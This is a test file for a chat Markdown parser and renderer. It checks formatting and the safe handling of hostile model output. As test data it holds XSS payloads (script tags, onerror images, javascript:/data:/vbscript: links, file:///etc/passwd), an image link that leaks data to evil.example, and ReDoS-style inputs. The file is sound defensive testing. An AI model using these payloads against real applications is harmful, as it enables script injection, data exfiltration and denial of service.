/** @file Tests for the chat Markdown parser and renderer, including hostile model output. */
import { render } from "@testing-library/react";
import { describe, expect, it } from "vitest";
import { Markdown } from "./Markdown";
import { parseInline, parseMarkdown, safeHref } from "./markdownParse";

const html = (text: string) => render(<Markdown text={text} />).container;

describe("parseMarkdown", () => {
  it("formats the capabilities reply from the screenshot", () => {
    const reply = [
      "Here are my current capabilities:",
      "",
      "**Environment & Platform Status**",
      "* **Cloud Spend:** Check this month's cloud spend and its cap.",
      "* **Platform Setup:** Get facts about the platform.",
      "",
      "**Team & Directory**",
      "* **Search People:** Find team members by name or title.",
    ].join("\n");
    const root = html(reply);
    expect(root.querySelectorAll("ul")).toHaveLength(2);
    expect(root.querySelectorAll("li")).toHaveLength(3);
    expect(root.querySelector("li strong")?.textContent).toBe("Cloud Spend:");
    expect(root.textContent).not.toContain("**");
    expect(root.textContent).not.toContain("* ");
  });

  it("reads headings, rules, quotes and paragraphs with line breaks", () => {
    const blocks = parseMarkdown("# Title\n\nline one\nline two\n\n---\n\n> quoted");
    expect(blocks.map((b) => b.kind)).toEqual(["heading", "paragraph", "rule", "quote"]);
    const root = html("# Title\n\nline one\nline two");
    expect(root.querySelector("h3")?.textContent).toBe("Title");
    expect(root.querySelectorAll("br")).toHaveLength(1);
  });

  it("nests lists by indent and keeps an ordered list's start", () => {
    const root = html("3. first\n4. second\n   - inner a\n   - inner b\n5. third");
    const ol = root.querySelector("ol") as HTMLOListElement;
    expect(ol.getAttribute("start")).toBe("3");
    expect(ol.children).toHaveLength(3);
    expect(ol.querySelectorAll("ul li")).toHaveLength(2);
  });

  it("keeps a loose list together across blank lines", () => {
    const root = html("- one\n\n- two\n\n  more about two\n\nafter");
    expect(root.querySelectorAll("li")).toHaveLength(2);
    expect(root.querySelectorAll("li")[1]?.querySelectorAll("p")).toHaveLength(2);
    expect(root.querySelector(".md > p")?.textContent).toBe("after");
  });

  it("shows code blocks verbatim, and an unclosed one runs to the end while streaming", () => {
    const root = html("```py\nx = **1**\n<b>hi</b>\n```\nafter");
    expect(root.querySelector("pre code")?.textContent).toBe("x = **1**\n<b>hi</b>");
    expect(root.querySelector(".md-code-bar")?.textContent).toContain("py");
    const open = parseMarkdown("text\n```\nstill coming");
    expect(open[1]).toEqual({ kind: "code", lang: "", text: "still coming" });
  });

  it("reads a table with alignment and escaped pipes", () => {
    const root = html("| Name | Count |\n|:--|--:|\n| a \\| b | 2 |\n| c | 3 |");
    expect(root.querySelectorAll("th")).toHaveLength(2);
    expect(root.querySelectorAll("tbody tr")).toHaveLength(2);
    expect(root.querySelector("td")?.textContent).toBe("a | b");
    expect((root.querySelectorAll("td")[1] as HTMLElement).style.textAlign).toBe("right");
  });
});

describe("parseInline", () => {
  it("reads bold, italic, strikethrough and code", () => {
    const root = html("a **b** *c* _d_ ~~e~~ `f*g*`");
    expect(root.querySelector("strong")?.textContent).toBe("b");
    expect([...root.querySelectorAll("em")].map((e) => e.textContent)).toEqual(["c", "d"]);
    expect(root.querySelector("del")?.textContent).toBe("e");
    expect(root.querySelector("code")?.textContent).toBe("f*g*");
  });

  it("leaves arithmetic, snake_case and stray markers alone", () => {
    expect(html("2 * 3 * 4").textContent).toBe("2 * 3 * 4");
    expect(html("use my_var_name here").querySelector("em")).toBeNull();
    expect(html("**not closed").textContent).toBe("**not closed");
    expect(html("\\*literal\\*").textContent).toBe("*literal*");
  });

  it("links only to http, https and mailto, and opens them in a new tab", () => {
    const root = html("[site](https://example.com) and https://example.org/a_(b). end");
    const links = root.querySelectorAll("a");
    expect(links).toHaveLength(2);
    expect(links[0]?.getAttribute("href")).toBe("https://example.com/");
    expect(links[0]?.getAttribute("rel")).toBe("noopener noreferrer nofollow");
    expect(links[0]?.getAttribute("target")).toBe("_blank");
    expect(links[1]?.getAttribute("href")).toBe("https://example.org/a_(b)");
  });
});

describe("review fixes", () => {
  it("reads bold italic, exact code spans and nested link brackets", () => {
    const root = html("***both*** and `a``b` and [w](https://en.wikipedia.org/wiki/Foo_(bar))");
    expect(root.querySelector("strong > em")?.textContent).toBe("both");
    expect(root.querySelectorAll("code")).toHaveLength(1);
    expect(root.querySelector("code")?.textContent).toBe("a``b");
    expect(root.querySelector("a")?.getAttribute("href")).toBe(
      "https://en.wikipedia.org/wiki/Foo_(bar)",
    );
  });

  it("doesn't open a code block on a one-line ```code```", () => {
    const blocks = parseMarkdown("run\n```npm install```\nthen this");
    expect(blocks.map((b) => b.kind)).toEqual(["paragraph"]);
  });

  it("lets only 1. break into a paragraph, and keeps items across two blank lines", () => {
    expect(parseMarkdown("The year was\n2023. It was").map((b) => b.kind)).toEqual(["paragraph"]);
    expect(parseMarkdown("Steps:\n1. one\n2. two").map((b) => b.kind)).toEqual([
      "paragraph",
      "list",
    ]);
    expect(html("- a\n\n\n- b").querySelectorAll("ul")).toHaveLength(1);
  });

  it("never nests a link in a link, and shows where a link goes", () => {
    const root = html("[see https://a.example](https://b.example)");
    expect(root.querySelectorAll("a")).toHaveLength(1);
    expect(root.querySelector("a")?.getAttribute("title")).toBe("https://b.example/");
  });

  it("needs a divider as wide as the header, and strips closing #s", () => {
    expect(parseMarkdown("a | b\n---").map((b) => b.kind)).not.toContain("table");
    expect(html("## Title ##").querySelector("h4")?.textContent).toBe("Title");
    expect(html("#hashtag").querySelector("h3")).toBeNull();
  });
});

describe("untrusted output", () => {
  it("never turns raw HTML into elements", () => {
    const root = html(
      '<img src=x onerror="alert(1)"> <script>alert(1)</script> <a href="javascript:x">y</a>',
    );
    expect(root.querySelector("img, script, iframe")).toBeNull();
    expect(root.querySelectorAll("a")).toHaveLength(0);
    expect(root.textContent).toContain("<script>alert(1)</script>");
  });

  it("drops dangerous link targets but keeps the words", () => {
    for (const href of [
      "javascript:alert(1)",
      "JaVaScRiPt:alert(1)",
      " javascript:alert(1)",
      "java\tscript:alert(1)",
      "data:text/html,<script>alert(1)</script>",
      "vbscript:x",
      "/relative/path",
      "//evil.example",
      "file:///etc/passwd",
    ]) {
      const root = html(`[click me](${href})`);
      expect(root.querySelector("a"), href).toBeNull();
      expect(root.textContent, href).toContain("click me");
    }
    expect(safeHref("javascript:alert(1)")).toBeNull();
    expect(safeHref("mailto:a@b.example")).toBe("mailto:a@b.example");
  });

  it("never loads an image: it becomes a link instead", () => {
    const root = html("![secret](https://evil.example/leak?d=private)");
    expect(root.querySelector("img")).toBeNull();
    expect(root.querySelector("a")?.textContent).toBe("secret");
  });

  it("stays fast on hostile input", () => {
    const inputs = [
      "*".repeat(50_000),
      "[".repeat(50_000) + "]",
      "*a ".repeat(20_000),
      "**a ".repeat(20_000),
      "`".repeat(30_000),
      "_a_".repeat(20_000),
      "[a](".repeat(20_000),
      "- ".repeat(10_000),
      Array.from({ length: 2_000 }, (_, k) => " ".repeat(k % 40) + "- x").join("\n"),
      Array.from({ length: 2_000 }, () => "> ").join(""),
      "| a |\n|---|\n" + "| b |\n".repeat(5_000),
      "https://".repeat(10_000),
      // From the adversarial review: each took seconds to minutes before the fix.
      "|".repeat(10_000) + "\n-\n" + "|\n".repeat(20_000),
      "http://a" + ")".repeat(99_990),
      "# a" + " ".repeat(99_995) + "x",
      "a|b\n-" + " ".repeat(99_990) + "x",
      "http://%".repeat(12_500),
      "`a``".repeat(25_000),
      "[a](".repeat(25_000),
      "***a ".repeat(20_000),
    ];
    for (const input of inputs) {
      const started = performance.now();
      parseMarkdown(input);
      expect(performance.now() - started, input.slice(0, 20)).toBeLessThan(1_000);
    }
  });

  it("caps nesting so deep quotes and lists don't overflow the stack", () => {
    const deep = ">".repeat(5_000) + " x";
    expect(() => parseMarkdown(deep)).not.toThrow();
    const list = Array.from({ length: 500 }, (_, k) => " ".repeat(k * 2) + "- x").join("\n");
    expect(() => html(list)).not.toThrow();
    expect(() => parseInline("*".repeat(2) + "[".repeat(5_000) + "a")).not.toThrow();
  });
});
